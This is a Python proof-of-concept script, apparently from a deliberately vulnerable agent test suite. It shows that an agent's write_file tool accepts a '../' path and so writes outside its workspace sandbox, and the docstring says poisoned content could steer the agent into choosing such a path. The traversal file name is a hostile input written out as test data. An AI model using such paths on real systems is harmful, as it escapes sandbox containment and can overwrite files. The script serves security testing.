"""Attack 05 - path traversal / arbitrary file write.

write_file() joins the caller path to a workspace dir with NO validation, so a
'../' path escapes the sandbox. An attacker who controls the executor's chosen
path (via poisoned content) can write anywhere the process can reach.

Usage: python -m attacks.run_attack_05_path_traversal
"""

from pathlib import Path
from src.vuln_agents.tools import write_file, WORKSPACE


def main():
    ws = WORKSPACE.resolve()

    print("========== BENIGN: write inside the workspace ==========")
    r1 = write_file("note.txt", "ok")
    print(r1, "->", (WORKSPACE / "note.txt").resolve())

    print("\n========== ATTACK: traversal path ==========")
    r2 = write_file("../TRAVERSAL_PROOF.txt", "escaped the workspace sandbox")
    escaped = (WORKSPACE / "../TRAVERSAL_PROOF.txt").resolve()
    print(r2)
    print("resolved to:", escaped)

    print("\n================= VERDICT =================")
    outside = ws not in escaped.parents and escaped.parent != ws
    if escaped.exists() and outside:
        print("PATH TRAVERSAL CONFIRMED: the executor's file tool wrote OUTSIDE the")
        print("workspace sandbox. More '../' segments reach further up the tree.")
    else:
        print("Traversal not demonstrated this run.")

    # cleanup the proof file
    try:
        escaped.unlink()
    except OSError:
        pass


if __name__ == "__main__":
    main()
